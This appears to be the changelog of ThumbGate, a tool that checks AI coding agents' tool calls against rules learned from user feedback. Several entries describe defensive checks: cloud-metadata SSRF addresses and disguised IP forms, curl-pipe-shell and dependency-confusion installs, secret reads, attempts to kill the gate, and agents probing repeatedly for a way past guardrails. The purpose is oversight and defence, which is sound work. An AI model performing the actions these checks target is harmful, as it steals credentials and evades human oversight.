- 14237a3: A learned rule now also catches the same command written another way: flag order, `yarn x` for `npm run x`, `cd dir && node f.js`, `npx` and `sudo` wrappers, quoting and case, `-a` for `--app`, `del` for `delete`. A match needs every token of the learned command, so a different branch or environment never matches. On the repeat-mistake benchmark, rewordings noticed went from 2/20 to 14/20 with 0 false alarms; they still warn unless `THUMBGATE_THUMBS_DOWN_BLOCKS=1`.
- e932c67: Anonymous usage pings are now off until you turn them on with `thumbgate telemetry on` (or `THUMBGATE_TELEMETRY=1`). `thumbgate telemetry status` shows the state, `thumbgate telemetry off` turns it back off, and `THUMBGATE_NO_TELEMETRY=1` or `DO_NOT_TRACK=1` still win over everything. Every sender (CLI ping, activation events, first-block events, update check, feedback ping) reads one shared answer.
- 8b915ce: The dashboard footer now shows how helpful your lessons have been: the share of 👍 votes across lessons that were voted on, with the up and down counts. Also adds the Netlify route a Slack app can use for 👍/👎 on agent messages (`/hooks/slack-feedback`, off until its signing secret and an API key are set on the Netlify project): a click is recorded through the capture API, and a 👎 gets a one-tap reason picker.
- 7546b7e: A thumbs-down can now carry a one-tap reason (`reason`: wrong-action, bad-output, ignored-instruction, unverified-claim, unsafe, other) on `capture_feedback`, `POST /v1/feedback/capture` and `thumbgate capture --reason=`. With no typed words the reason becomes the lesson's "what went wrong", sets decision vs execution, and is stored on the event as `reason:<code>`. Also adds Slack building blocks (`scripts/slack-feedback.js`): the 👍/👎 `feedback_buttons` block, Slack signature check, and click-to-feedback mapping. No Slack route is wired yet.

### Patch Changes

- c802d9f: The demo page now says what the shipped hooks do: a thumbs-down warns on the next try by default and refuses only with `THUMBGATE_THUMBS_DOWN_BLOCKS=1`. Checked by replaying the real hooks (default install: warning, command still runs; with the setting: deny).
- 1696390: Fix: the one-time Pro question no longer disappears now that usage pings are off by default. It is skipped only after an explicit no (`thumbgate telemetry off`, `THUMBGATE_NO_TELEMETRY=1`, `DO_NOT_TRACK=1`); the answer is the person's own typed message, sent once.
- d86174a: `thumbgate recap` now has an Oversight line: how many blocked calls were not retried and allowed within the one-hour outcome window, how many were allowed after a block, and a SHA-256 digest of the block rows that a reviewer can recompute from the audit log.
- 9ced956: The sitemap now lists /pilot, the one team offer, so crawlers and answer engines can find it.
- cd9aa79: The VS Code marketplace listing now links to thumbgate.ai and no longer shows maintainer publishing notes (moved to docs/IDE_MARKETPLACE_DISTRIBUTION.md).

## 1.84.0

### Minor Changes

- 2283914: Sync your machine to the hosted dashboard, opt-in and signed-in only. `npx thumbgate sync login` prints a code you approve in the signed-in browser; it then backfills your feedback, lessons, blocks and warnings, and the session-start and prompt hooks keep them current (one push per 10 minutes at most). Only redacted summaries leave the machine: no tool inputs, commands, chat windows or file paths, and stores on the excluded list are never read. `sync status` shows what is linked, `sync logout` unlinks, `THUMBGATE_HOSTED_SYNC_UP=0` turns the hooks off. The empty hosted dashboard now says how to link a machine. Before this, the hosted dashboard showed 0 feedback for an account whose laptop held hundreds of events.

### Patch Changes

- eb73a87: Say one thing about the team pilot everywhere: a 14-day, request-only pilot with no dollar figure, matching /pricing and /pilot. The demo, install page, CLI help, outreach text and generated pages said a 30-day pilot or "$500".
- 1b6e622: Add a repeat-mistake benchmark script (kept out of the npm package) that replays a thumbs-down through the real hooks and reports how many exact and reworded repeats a learned rule catches.
- 800cfd4: Close the open code-scanning alerts (product-facts regex and escaping, test URL checks) and make two gate messages say what the gate does: the deploy force-push block also denies `--force-with-lease`, and freeze mode blocks every edit.

## 1.83.7

### Patch Changes

- 4a85831: Pricing page keeps CLI attribution: a visitor sent from the CLI (utm_source=cli) now has that source on every pricing ping and on the Get Pro links, so pricing-page checkout clicks count in the CLI funnel's cliCheckoutClicks instead of showing as organic.
- e10161b: README: new "A feedback loop, not a black box" section that says what stats, effect, recap, improve and the Pro DPO export do today, and states plainly that ThumbGate does not retrain your model or analyze text sentiment. Adds docs/positioning/2026-12-agent-feedback-loop.md.

## 1.83.6

### Patch Changes

- c954889: `thumbgate lesson-consolidate --all-projects` checks every lesson in the store, including old lessons saved before project tracking (no `projectKey`), which the default project-scoped pass never sees. On one real store 781 of 793 lessons were unkeyed, so the pass reported 0 lessons checked.

## 1.83.5

### Patch Changes

- e77e326: Every refusal now ends with one line naming the gate and the exact `npx thumbgate unblock` command, or says no override exists.
- d22a56c: The background version check is quiet now. When the installed runtime is already on the latest release, one small conditional request to npm's public `latest` page answers "unchanged" and nothing else starts: no npm process, no install lookups. Only a changed release (or one still cooling down) runs the full check. The Claude app usage bar also reads the public version at most every 30 minutes instead of every 5.

## 1.83.4

### Patch Changes

- ef1ee0b: `thumbgate lesson-consolidate` now reports the repeat-miss rate per rule (worst five in the text report, top ten in `--json` as `rules`) and plans never-shown rules for demotion: a thumbs-down lesson older than 30 days that was not injected once, while the injection log covers 30 days, is demoted as `dead:never-shown-<days>d`. Backups and `--apply` behave as before.
- dbba8ec: The session-start risk pause counts only the thumbs-down given in the current project, so work in one repo no longer opens with a pause about another repo's mistakes.

## 1.83.3

### Patch Changes

- 545745a: A chat reply sent as the person no longer needs an evidence file when it is one of a short closed list of acknowledgements ("Thanks", "Thanks, will do", "On it", "Got it", "I'll take a look"), sent through a Slack, Teams or Microsoft 365 chat tool with at most two routing ids in known id formats. Any other text, number, status word or extra field still needs the file.
- e0876ea: The claim parser reads one sentence at a time, so a claim no longer drags in the sentence before it, and a claim with no verifier is reported as unverifiable and not blocking.
- 3884d08: The Cursor plugin hooks no longer block work when ThumbGate is slow. They use the installed runtime first (npx only as a last resort, with --prefer-offline, so no npm registry check on every call), give each call a 4 second budget, and on no answer allow everything except catastrophic commands.
- aea10ba: Fix the hook-lexical-lessons test: per-call lessons are off by default since 4 Dec 2026, so the test turns them on with THUMBGATE_HOOK_LESSONS=1.
- 4410f6f: The pricing page now sends its offer and checkout clicks to Google Analytics 4, so click counts there match the first-party numbers.

## 1.83.2

### Patch Changes

- 94cc05c: ask_nemotron only accepts free Nemotron model ids, so the server key cannot be used for paid inference.

## 1.83.1

### Patch Changes

- e2ea8af: thumbgate nemotron: --send=false stays a dry run, flags missing a value and bad --max-tokens are rejected, and provider error text is redacted before it is shown.

## 1.83.0

### Minor Changes

- 3110ec4: New MCP tool ask_nemotron: agents ask NVIDIA Nemotron one question (free via OpenRouter or NVIDIA NIM). Dry run by default; the prompt is redacted first.
- cfc8fb5: New `thumbgate nemotron "<prompt>"`: one chat call to an NVIDIA Nemotron model so an agent can use it for inference. It uses `NVIDIA_API_KEY` (build.nvidia.com), then `OPENROUTER_API_KEY` (free Nemotron models), then any OpenAI-compatible endpoint. Dry run by default; nothing leaves the machine without `--send`, and secrets are redacted first.
- 9cb8a41: `thumbgate rule-audit --send` now uses NVIDIA Nemotron on build.nvidia.com when `NVIDIA_API_KEY` is set (SubQ and a custom endpoint still win), so the audit runs on a free developer key. The key is read from the environment only. Dry run stays the default.

### Patch Changes

- c6199e6: Rule audit now strips reasoning blocks, finds the JSON object inside prose and retries once when a model reply is not JSON.
- 91a108d: `thumbgate rule-audit --send` can now use free NVIDIA Nemotron models on OpenRouter when `OPENROUTER_API_KEY` is set (SubQ, a custom endpoint and `NVIDIA_API_KEY` still win). The weekly audit workflow passes both keys when present.

## 1.82.0

### Minor Changes

- c2b8c85: New `thumbgate brief "<task>"`: a pre-task packet with the lessons that fit the task and your pinned rules, so an agent reads what ThumbGate already knows before it starts. `thumbgate brief pin "<rule>" --must-match file:regex` pins a rule with a check against the code, and `thumbgate brief verify` exits 1 when a pin has drifted from the code. Read-only apart from the pins file, secrets redacted.

## 1.81.0

### Minor Changes

- 89c5543: New `thumbgate recap`: a shareable markdown summary of the last 7 days (or `--since`) for a standup, PR comment or handoff. It lists blocks and false blocks, the lessons captured from thumbs, and the git commit each block happened around. Read-only, secrets redacted, nothing added to the PreToolUse hook.

### Patch Changes

- aa150b0: Homepage hero now matches 1.80.0: one thumbs-down warns the agent with your reason (it no longer says Claude Code "will not run it again").
- f834922: The /lessons app page is now noindex, so search engines index the guides and learn pages instead of an app screen.
- c39f8b0: Welcome emails (signup, newsletter and Pro trial) now end with a concrete offer: reply with the mistake your agent keeps repeating and we write the gate for you.

## 1.80.0

### Minor Changes

- e1d7c16: Faster, quieter gates from a team's field report (4 Dec 2026). Read-only calls (`Read`, `Grep`, `ls`, `git log`) skip the engine: 129 ms to 36 ms median per call. The PreToolUse check has a 1.5 s budget; past it, only the hard blocks decide (under strict mode, or for a change to the agent's own config, it denies instead), so a slow check never stalls a send, commit or push. Cursor's MCP gate gets a 2.5 s budget of its own; past it the hard blocks decide, and the hook stays fail-closed, so a hang still ends in a block, not a send. A thumbs-down is now a note by default instead of refusing the next similar call (`THUMBGATE_THUMBS_DOWN_BLOCKS=1` brings refusals back). Deploy and completion checks now look at what the turn ran, not at words, so quotes and "nothing was deployed" no longer fire. Lessons go in once per prompt, scoped to the project, and a lesson the same mistake follows 3 times is retired. Every block writes one line to `~/.thumbgate/blocks.log` (`thumbgate blocks --log`). The IDE extension now installs on Cursor's VS Code base (`engines.vscode ^1.96`). Hard blocks (self-protect, secrets, force-push) are unchanged.

### Patch Changes

- 6787ce6: Dashboard no longer flashes a signed-out "Sign in to ThumbGate" bar or a "memory-log.jsonl · 0 B" footer while a signed-in session is still loading. It shows "Checking your session…" until the session check answers.
- 570c56e: Homepage gets a launch-list form (email plus an optional "what did your agent last do that you had to undo?" answer), posting to the new `/api/launch-list` alias of the existing signup endpoint, which now stores that answer.
- f292ec9: The meta-agent Stop hook now runs only when the feedback log changed since its last run, and never makes an LLM call when there are no recent failures. The EGM prompt hook injects each guidance block once per session instead of on every prompt. Both cut repeated token spend at every agent turn.

## 1.79.2

### Patch Changes

- ef58641: `thumbgate init` now ends by telling you to run `npx thumbgate doctor` first, which prints `Overall: READY` when the hooks are wired, then the feedback self-test. The README Quick Start already said this; the CLI's own "NEXT" box pointed only at the self-test, so almost nobody ran `doctor`.

## 1.79.1

### Patch Changes

- 41efd29: `thumbgate init` now asks one optional question in an interactive terminal: "What would make ThumbGate Pro worth $19/mo to you?" Enter skips and it is never asked again. The answer goes out as an anonymous telemetry ping (install id plus the text). `npx thumbgate pro-ask` answers it any time. Never asked in CI, without a TTY, for Pro installs, with telemetry off, or with `THUMBGATE_NO_PRO_ASK=1`.
- 21fc737: New opt-in, warn-only check for risky package installs. Set `THUMBGATE_RISKY_INSTALLS=1` and ThumbGate warns (never blocks) when an agent installs from a git URL, web address or archive file, points npm or pip at a non-public registry or index (dependency confusion), turns on install scripts for every dependency, or installs system-wide with sudo or `--break-system-packages`. Lookalike package names and `curl | sh` were already flagged by built-in checks.

## 1.79.0

### Minor Changes

- 6e4e7ef: New `thumbgate linear` command for Linear's "Work on issue" menu. `thumbgate linear install` writes the Custom script entry in `~/.linear/coding-tools.json` (it will not replace another tool's entry without `--force`). When you pick Work on issue > Custom script, `thumbgate linear open` looks up ThumbGate lessons that match the issue, puts them in front of Linear's prompt, and starts Claude Code (or `--agent=codex`, or `THUMBGATE_LINEAR_AGENT`) in the issue's work directory. The lessons are context; blocking still comes from the ThumbGate hooks in the agent.

### Patch Changes

- c790075: Approval gates in strict mode now show Claude Code's own permission prompt, so the person approves a held call with one key instead of reading a deny log line. Only where Claude Code shows that prompt to a person (not in bypass mode, autonomous runs or other agents); `THUMBGATE_APPROVAL_PROMPT=0` keeps the old deny.

## 1.78.0

### Minor Changes

- 0c6bfee: New warn-only check `cloud-metadata-ssrf`: a Bash network command or fetch tool that reaches cloud instance metadata (169.254.169.254, ECS/EKS credential endpoints, metadata.google.internal, fd00:ec2::254, Alibaba, Azure WireServer), any link-local address, an IP written in a disguised form (2852039166, 0xa9fea9fe, ::ffff:a9fe:a9fe), or a DNS-rebinding name now gets a warning naming the decoded address. Ideas taken from Perplexity's write-up of an autonomous AI attacker. Block it with `THUMBGATE_HARD_BLOCK_GATES=cloud-metadata-ssrf`; turn it off with `THUMBGATE_METADATA_CHECK=0`.
- d071a4c: New warn-only check `probe-storm`: when one session's tool calls keep getting refused in a short window (an agent probing for a way past the guardrails, the pattern in Perplexity's write-up of an autonomous AI attacker), ThumbGate warns once with the count instead of letting the run grind on silently. See docs/designs/2026-12-03-probe-storm.md for the thresholds and how to turn it off.

## 1.77.1

### Patch Changes

- 28e7343: Cursor shell gate no longer blocks every command when its check is slow or its runtime is broken. The check now runs under a 6-second budget (`THUMBGATE_CURSOR_GATE_BUDGET_MS`), well under Cursor's 10-second hook timeout. If it cannot finish, or a native module such as better-sqlite3 does not load, every call that blocks by default (catastrophic commands, secrets, self-protect, money, holds, protected-branch pushes and blocks earned from your own thumbs-down) is still denied, strict mode denies, and anything else is allowed with a warning that names `npx thumbgate doctor`. The runtime auto-update now rebuilds better-sqlite3 after an install that had to skip scripts, and refuses to swap in a runtime whose native modules stop loading compared with the current one, or whose Cursor check does not answer a plain allow.

## 1.77.0

### Minor Changes

- 3492e67: Mastra adapter: `ThumbGateProcessor` checks every Mastra tool call against your ThumbGate rules before it runs (blocked calls retry the step with the reason) and scrubs secrets and injected instructions from tool results.

### Patch Changes

- 6465263: thumbgate.ai/setup-prompt.md: a page you paste into a coding agent so it installs ThumbGate, checks the wiring and proves one block.
- 9f13e83: The skill exported by `thumbgate wiki --skills` now opens its description with an imperative trigger ("Use when a task runs or edits any of: ...") instead of a generic summary. FrontierMemory 1.0 (Letta Research) found agents load skills with imperative trigger descriptions far more often.

## 1.76.0

### Minor Changes

- dc3dc66: New `thumbgate log`: query ThumbGate's raw logs directly instead of only the lessons distilled from them. `describe` lists the three tables (feedback: every thumb as captured; lessons: what was written from them; decisions: every gate allow/warn/deny on a tool call) with columns, row counts and date range; `search <terms>` gives ranked full-text matches with table and row number; `read <table> <seq> [--to N]` prints the verbatim records around a match; `query "<SELECT ...>"` runs read-only SQL, with a `json` column on every table for `json_extract()`. Read-only and local: the logs load into an in-memory SQLite database per call, only single read-only statements run, text is secret-redacted, and only this project's rows are read unless `--all-projects`. Idea from Hatchery's "The bitter lesson for agent memory", which found agents that search their verbatim event logs at query time match or beat memory systems that compress experience up front.

### Patch Changes

- f25bdbc: Lesson wiki: a thumbs-down and a thumbs-up on the same command no longer both land in the exported skill as "don't" and "do". The older of the two entries is marked contested, linked to the newer thumb that contradicts it, and left out of `.claude/skills/thumbgate-lessons/SKILL.md` until that thumb is retired (on a tie the mistake stands). `thumbgate wiki` reports contested entries and flags any that a gate still enforces; gates themselves are not changed. Idea from Hatchery's "The bitter lesson for agent memory" (cached memories keep links to their source events and are invalidated by a newer contradicting event).

## 1.75.1

### Patch Changes

- fd21cd1: Local dashboard pages no longer link the hosted-only funnel script, so a fresh npm install shows no strict-MIME console error on the Lessons page.

## 1.75.0

### Minor Changes

- 9cc9d0e: New `thumbgate wiki`: a lesson wiki between raw thumbs and the rules built from them (WikiSkill, arXiv 2608.27454). It merges thumbs and recovered failures (a failed command the agent fixed the same way in 2+ sessions) into one entry per mistake or practice, so a second thumbs-down on the same command or in similar words updates the existing entry (revision, history, repeat count) instead of becoming another rule. Each entry keeps the mistake and the person's correction apart, runs the Goldfish check, links the gates that enforce it, and keeps a person's notes across rebuilds. `thumbgate wiki --skills` compiles the proven entries into a Claude Code skill at `.claude/skills/thumbgate-lessons/SKILL.md` (`--skills=agents` or `all` for `.agents/skills/`), so agents and models that load skills get the lessons even where ThumbGate's hooks don't run. Opt-in: nothing runs until `thumbgate wiki` is run once; after that each captured thumb and each session start keep the wiki and the exported skill current (`THUMBGATE_LESSON_WIKI=off` stops it). Blocking is unchanged.

## 1.74.1

### Patch Changes

- 4041e54: Lessons shown before a tool call now carry one concrete example: when a lesson recorded the action that earned its thumbs-down (the command, tool input or file), the "Past mistakes" and "Recent mistakes" blocks add it as an indented `✗ thumbed down:` line under the fix. Lessons without a recorded action read as before. The line is cut at 100 characters, travels with its lesson through the 2-lessons-per-call cap, and is never shown when it holds an email, phone number or street address that is not already in the current call. Idea from arXiv 2611.40122 ("Video models are in-context learners"): a rule stated in text alone did worse than the same rule with one example.
- Re-release of 1.74.0, whose npm publish stopped at the package size check (the size cap is raised in #5640). Same changes as 1.74.0.

## 1.74.0

### Minor Changes

- 96cc185: `thumbgate lesson-consolidate` now also finds lessons that do not change behavior: a lesson shown at least 3 times where the same mistake came back after at least half of those showings. They are listed with `ineffective:<repeats>/<shown>`, the report shows repeat mistakes per 100 lessons shown now and over the remaining lessons, and `--apply` demotes them (after a backup, nothing deleted) so they stop taking context.
- fca1734: Two false blocks from field use are fixed. The commit secret scan no longer waits on git's file-system monitor or `index.lock` (it runs with `core.fsmonitor=false` and `GIT_OPTIONAL_LOCKS=0`), caps all its git calls together at 20 s on top of 10 s each (`THUMBGATE_COMMIT_SCAN_MS`, at most 50 s), so it cannot outlast the hook time-out, and when it cannot finish the refusal says so and names every cause (error code, time, git subcommand, whether the folder exists) with advice that fits (literal path, smaller commit or retry), instead of telling the agent to remove a secret (#5622). A scan that did not finish still refuses the commit, and a lone commit into a `~user`, glob or brace folder is now scanned instead of skipped. `self-protect-kill` no longer runs past `;`, `&&` or `|` into a later command that only mentions `~/.thumbgate`; kills of ThumbGate through `$(...)`, backticks, quotes, a backslash-escaped `|` or a line continuation are still caught.
- 96cc185: `thumbgate gate-stats` now shows refusals and warnings from the project's decision log, per gate: "Refused (the tool call did not run)" and "Warned (the call ran with a note)", for the last 24 hours (`--hours N`) or one session (`--session <id>`). A gate's name inside lesson or warning text is a mention, not a refusal, and is never counted.
- 2a22fca: One budget for lesson text across every hook (#5623). A lesson already shown in a session is not shown again by another hook (the plugin hook, `gate-check`, the prompt hook), lesson text is capped at 1,200 characters per call and 24,000 per session (`THUMBGATE_CONTEXT_BUDGET`, `off` to turn off), and after a compaction the session can see its lessons again. Refusals and gate warnings are never trimmed. A replay modelled on the reported session (673 blocks, about 228,000 characters) shows 97% less text with every matching lesson still shown once. Lines that point into a folder under your home that no longer exists are dropped, and `thumbgate lesson-drift` / `lesson-consolidate --apply` now catch lessons that send agents to such a folder (#5624).

### Patch Changes

- Review follow-ups to #5636: `gate-stats` counts a denial as a refusal only when the current enforcement mode keeps it (warn-by-default turns most denials into warnings, so those count as warnings), reads up to 64 MB of the decision log and says when it read less, and `lesson-consolidate` credits each thumbs-down to the one nearest showing of a lesson within a week, so one late mistake cannot demote a lesson that worked.

- 6a3b766: Homepage footer shows the version published on npm, not the unpublished repo version.

## 1.73.1

### Patch Changes

- b16424c: The PreToolUse hook is about 3x faster. Each tool call starts a fresh Node process, and dense lesson retrieval loaded the local embedding model (onnxruntime) on every call just to embed the query: about 340 ms of gate-check time on a real Mac, hook p95 1,157 ms. `thumbgate gate-check` now ranks lessons lexically (the same path used when no embedder is installed), so relevant past mistakes are still shown. Set `THUMBGATE_HOOK_DENSE_LESSONS=1` to bring dense recall back in the hook. The MCP server and other warm callers keep dense retrieval.

## 1.73.0

### Minor Changes

- cfeecf3: Opt-in lesson dose experiment (`THUMBGATE_LESSON_DOSE=on`, or a list such as `1,3`). Each session is shown 1, 2 or 3 prompt lessons, picked by a hash so the session keeps its dose. The top lesson is the same at every dose, so `thumbgate effect` can say whether showing more lessons beside it cuts repeats, makes no difference, or starts to interfere, with the best dose, the fewest lessons that do as well, and the change per doubling. Off by default. Borrowed from arXiv 2611.40122 ("Video models are in-context learners").
- 4612bef: `thumbgate prove-blocks` re-checks every recorded block with a small checker that does not share the gate engine's code (the LCF / Isabelle kernel idea from Amazon Science's "Mathematical proof powered by AI, and no hallucinations"). A block counts as proven only when its rule's pattern, recompiled, matches the recorded command at a stated span. The report gives a proof rate, lists blocks that can no longer be re-derived (rule changed, command cut in the log), and flags proven blocks whose match runs across two separate commands as likely false blocks. Report only.
- 6d06881: ThumbGate now learns from the agent's own fixes, not only from thumbs. When a Bash command fails and a revised command works in the same session (`npm install` fails, `npm install --legacy-peer-deps` works), the pair is recorded locally with the person's prompt and the error. `thumbgate recovery` lists them and the fixes that recur across sessions as lesson candidates, and `thumbgate export-dpo --include-recovery` adds them to the DPO file. Every DPO pair now carries `metadata.edit` (the changed span and how big the change is). Recording never blocks and can be turned off with `THUMBGATE_RECOVERY_PAIRS=off`.
- 09693b8: Silent self-update: ThumbGate now keeps itself current with no prompts. Hooks check npm every 4 hours (was 24) in the background, install a release only after it has been `latest` for an hour, only with npm provenance and never when deprecated, self-test the new build before and after the swap, and roll back automatically if it fails. Deprecating a release on npm rolls every machine back. Older global, npx and plugin copies hand off to the self-updating runtime, so every install path runs the same newest build. After an update the next session shows one line: "ThumbGate updated to vX (was vY)." Installs retry without install scripts under npm 12's allow-scripts policy. `check-update` no longer reports a GitHub tag that npm doesn't serve yet. Off: `THUMBGATE_NO_AUTO_UPDATE=1` or `{"autoUpdate": false}` in `~/.thumbgate/config.json`.

### Patch Changes

- c163aaf: Status line shows "vX → Y available" when npm has a newer release (read from the background update check's cache, no network call). The homepage shows the latest npm release live, and the footer no longer labels the site build's version as npm's.
- 6d06881: Shipped gate fixes found by a long-context rule audit and checked by hand: `db-drop-table-production` no longer exempts `DROP TABLE latest_orders` ("test" inside "latest") and matches lowercase SQL; `deploy-force-push-main` and `force-push` catch `-f`/`--force` anywhere in the push; `protected-branch-push` blocks `--all` and `--mirror`; `package-lock-reset` catches `git checkout -- package-lock.json`; `local-only-git-writes` sees through `git -C <dir>`; `git-clean-force` catches `git clean -d -f`; `mcp-sql-execute-warn` matches uppercase DDL and no longer fires on "dropdown".

## 1.72.0

### Minor Changes

- 9e69388: Secret check: an AWS ARN no longer reads as a secret, and a call blocked only by the "likely secret assignment" heuristic can be let through once by the person. ThumbGate shows the person (never the agent) a one-time code; typing `approve S-xxxxxxxx` in chat lets that exact call run once within 10 minutes. Known-format tokens, Sonar findings and content from files or staged changes still always block. Every grant, miss and use is audited. Codes appear only in Claude Code run by a person and in Cursor's `beforeShellExecution` hook; other hosts keep the plain block. Off switch: `THUMBGATE_SECRET_APPROVE_ONCE=0`.

## 1.71.0

### Minor Changes

- 21d38db: `thumbgate lesson-goldfish --fresh-model` (opt-in) has a zero-context model read each lesson cold and say whether a new session could act on it, the real Goldfish from Google's Elephant-Goldfish Model. Dry run unless `--send`; lessons are redacted like `export-rules`, sent in batches of 40 to SubQ or any OpenAI-compatible endpoint (same setup as `rule-audit`), and the report shows where the model and the text check disagree. Report only.
- c880ed0: Critical mistakes block at the first thumbs-down. A directly recorded command whose own key is in a critical class (force push, `rm -rf`, `git reset --hard`, `npm publish`, secret reads, SQL drops, money moves; `config/risk-tolerance.json`) now becomes a blocking check at once instead of after three thumbs-downs. High and moderate commands keep the repeat rule. A noisy backtest still demotes it; overrides are audited but do not end it. An owned acceptance for `command:<key>` or `THUMBGATE_SEVERITY_BLOCK=0` releases it, and it lapses 30 days after the last qualifying thumbs-down.

### Patch Changes

- 21d38db: `thumbgate lesson-goldfish --all-projects` checks every lesson on the machine, including older lessons saved before they carried a project. Run in a folder with no lessons of its own, it now says so and points to `--all-projects` instead of printing "0 lessons, 100% pass".
- 21d38db: The Goldfish check no longer flags a copied "what to change" when the mistake was itself written as a rule ("Never ..."), which still teaches. A fresh-model read of 80 real lessons agreed with the text check on 68 (up from 59).
- 0b3167e: When a free install learns a rule past the 3-rule cap, the message now says which rule it was ("this was rule #4, so it is saved but not enforced"), and an anonymous `rule_cap_hit` event (cap and rule count only, never rule text; off with `THUMBGATE_NO_TELEMETRY=1`) lets the public funnel count how many installs reach that point.
- 41c4828: The once-a-week Pro line now also shows after a gate warning ("ThumbGate just flagged ..."), not only after a hard block. Since hard blocks became catastrophic-only, the line almost never showed. Same 7-day budget, same opt-out (`THUMBGATE_NO_UPSELL=1`), and the model still reads only the warning.

## 1.70.0

### Minor Changes

- 90cca98: `thumbgate init --ref <source>` records where the install command came from (the website now shows one per page, for example `--ref home`), sent with the anonymous usage events and saved once like `THUMBGATE_INSTALL_SOURCE`. On thumbgate.ai, Get Pro now goes straight to Stripe Checkout after one click, the Pro checkout page is one Pay button with a plain refund line, and install copies, tester runs and every `data-cta-id` click are counted.
- 0c45210: Memory controls. `npx thumbgate memory-export [--out <dir>]` writes everything ThumbGate remembers for the project to a folder of Markdown files: one file per active lesson (with id, signal, time and tags), `rules.md` with the learned rules, and the notes Claude kept through the memory tool. Secrets are redacted, demoted lessons and other projects' lessons are left out, and nothing in the store changes; it refuses to write into a non-empty folder. The memory tool also gets a read-only mode: `THUMBGATE_MEMORY_TOOL=read` lists `claude_memory` but refuses every write (`createMemoryTool({ readOnly: true })` in code), so an agent can read notes and rules without changing them.
- 4e39dda: `thumbgate rule-audit` now sends big rule sets as several small requests (`--chunk-tokens`, default 8k), streamed, with a capped output (`--max-tokens`, default 17k) and low reasoning effort on SubQ, then merges the findings; one failed request no longer loses the rest. `--config-gates` adds the gates shipped in config/gates. A weekly workflow audits the shipped gates and files findings for a human check.

## 1.69.0

### Minor Changes

- db4c288: Claude Code auto mode fit. Anthropic made auto mode the default for new sessions on Pro, Max, Ultra and Team plans, and in auto mode it sets aside allow rules broad enough to run arbitrary code (like `Bash(python:*)`) so those calls still reach its classifier. ThumbGate now does the same: with 👍 auto-approve on, a learned approval for an interpreter or one-off package runner (python, node, bash, npx, uvx, `npm exec`, `uv run`...) is left to the auto-mode classifier instead of skipping it. Other modes keep the approval. `thumbgate doctor` gains a "Claude Code auto mode" section (also in `--json` as `autoMode`): whether your mode is pinned or auto mode is turned off, broad allow rules that auto mode sets aside, and whether ThumbGate's auto-approve can skip the classifier.
- 9e371f5: Capturing feedback now runs the same Goldfish check as `thumbgate lesson-goldfish` on the new lesson. When a fresh session could not use it as written (it points at the chat, is too thin, or its fix just repeats the mistake), the capture result says so while the writing session still has the context to fix it: a `goldfish` field in the result, its own text block in the MCP `capture_feedback` reply, and a line in `thumbgate capture` output. Warn only: the lesson is saved either way.
- 5e5a13d: New `thumbgate risk-register` (alias `tolerance`): a risk tolerance declared in advance, after SaferAI's Frontier Risk Management Tracker. Your thumbs-downs from the last 30 days are grouped into mistake classes (same command or same specific tag), rated by declared severity (`config/risk-tolerance.json`), and every class over its tolerance without a blocking check is listed with its feedback ids and next step. Critical needs a block after 1 thumbs-down, high after 2, moderate after 3. Coverage is judged per thumbs-down; lessons, warnings and linked tests do not count as blocks. `~/.thumbgate/risk-tolerance.json` can add tags and patterns, tighten (never loosen) a tolerance, and record an owned, expiring risk acceptance. `--strict` exits 2 while any class is over tolerance.
- 55ad8e4: New warn-only check `warehouse-catalog-delete` in the db-write harness. It flags commands that wipe a whole data warehouse or lake catalog: `DROP DATABASE` / `DROP SCHEMA` (any case, including SQL sent through `aws athena`, `aws redshift-data`, `duckdb` or `psql`), `aws glue delete-*` and `batch-delete-*`, `aws redshift delete-cluster`, `aws redshift-serverless delete-namespace|workgroup`, `aws athena delete-work-group` and `bq rm`. Reads such as `SELECT`, `get-tables` and `describe-clusters` stay quiet. Warn only: the command still runs.
- 00e8fd0: `thumbgate session-start` now tells the agent which mistake classes are over the declared risk tolerance with no blocking check, and to stop autonomous work in them until a check or an owned acceptance exists. Turn it off with `THUMBGATE_RISK_PAUSE=0`.

### Patch Changes

- 8dac599: A store route can now say `"ownerCorrections": true`. A `capture_feedback` call on that route marked `reviewOrigin: "human"` is then saved as the owner's own thumb, tagged `owner-relayed`, so corrections the owner relays through an agent count in their numbers. Only the owner's route file (`~/.thumbgate/store-routes.json` or `THUMBGATE_STORE_ROUTES`) can turn this on; without it an agent's claim is still recorded as automated.
- f1ffef3: `thumbgate risk-register` counts corrections the owner relayed through an agent (tagged `owner-relayed` on an `ownerCorrections` route) like any other thumbs-down, and rates them by their mistake tag: provenance tags (`owner-relayed`, `claude-ai-project`, `igor-rules`) no longer form mistake classes of their own.
- f34d780: Add `config/risk-taxonomy.json`: every built-in gate mapped to one of 10 named risks, each with a severity, harm model, KRI, KCI and an owner per severity, enforced by `tests/risk-taxonomy.test.js`.

## 1.68.0

### Minor Changes

- fb806a2: New `thumbgate lesson-goldfish` (alias `goldfish`): the Goldfish check from Google's Elephant-Goldfish Model, applied to your lessons. A lesson is written in one session and read by the next one, which never saw the chat. Each lesson is read the way that fresh session reads it: does it stand on its own (not too thin, no "your last message" or "as I said", a known cause), does a thumbs-down carry a fix that is more than the mistake restated, and does it name anything a check could match (a file, command, URL, tool, PR number). Report only; nothing is edited. `--all` lists every flagged lesson, `--json` for scripts.
- a7a2ec4: `thumbgate scorecard` borrows SaferAI's risk-tracker method: each bar sits under one of four dimensions (identification, analysis, treatment, governance), shows progress on SaferAI's stepped 0-100 scale beside its strict pass/fail points (an unmet bar is capped at 90), names the log it was read from, and gives the next step that would raise it. The card also prints the measured ceiling (points lost on measured bars vs points waiting on unmeasured ones), a method version, a "not an audit" scope note, and links to the new /learn/proof-scorecard-method page. The nine bars and their points are unchanged.

### Patch Changes

- f67863e: Opt-in store routes for the MCP server. List tags and a project folder in `~/.thumbgate/store-routes.json` (or `THUMBGATE_STORE_ROUTES`), for example `{"routes":[{"tags":["personal"],"projectDir":"/Users/me/personal"}]}`. A `capture_feedback` or tag `search_lessons` call carrying one of those tags then uses that folder's store and project key, instead of whichever repo a hook last touched. Before this, a caller outside the hooked session (a cloud agent using the desktop MCP) could file a lesson in an unrelated repo's store, where its own searches never found it.
- bf5d763: A gate in the owner's own extra-gates file (`~/.config/thumbgate/extra-gates.json` or `THUMBGATE_EXTRA_GATES`) with `"action": "block"` and `"hardDeny": true` now refuses the call, the same as a block earned from the owner's thumbs-down. Gates in that file without `hardDeny` still only warn, as before.

  A `hardDeny` owner gate is now checked before the built-in warn gates, so a command that also matches a warning (for example `open -a "Google Chrome" <url>` and `deny-network-egress`) is still refused.

## 1.67.0

### Minor Changes

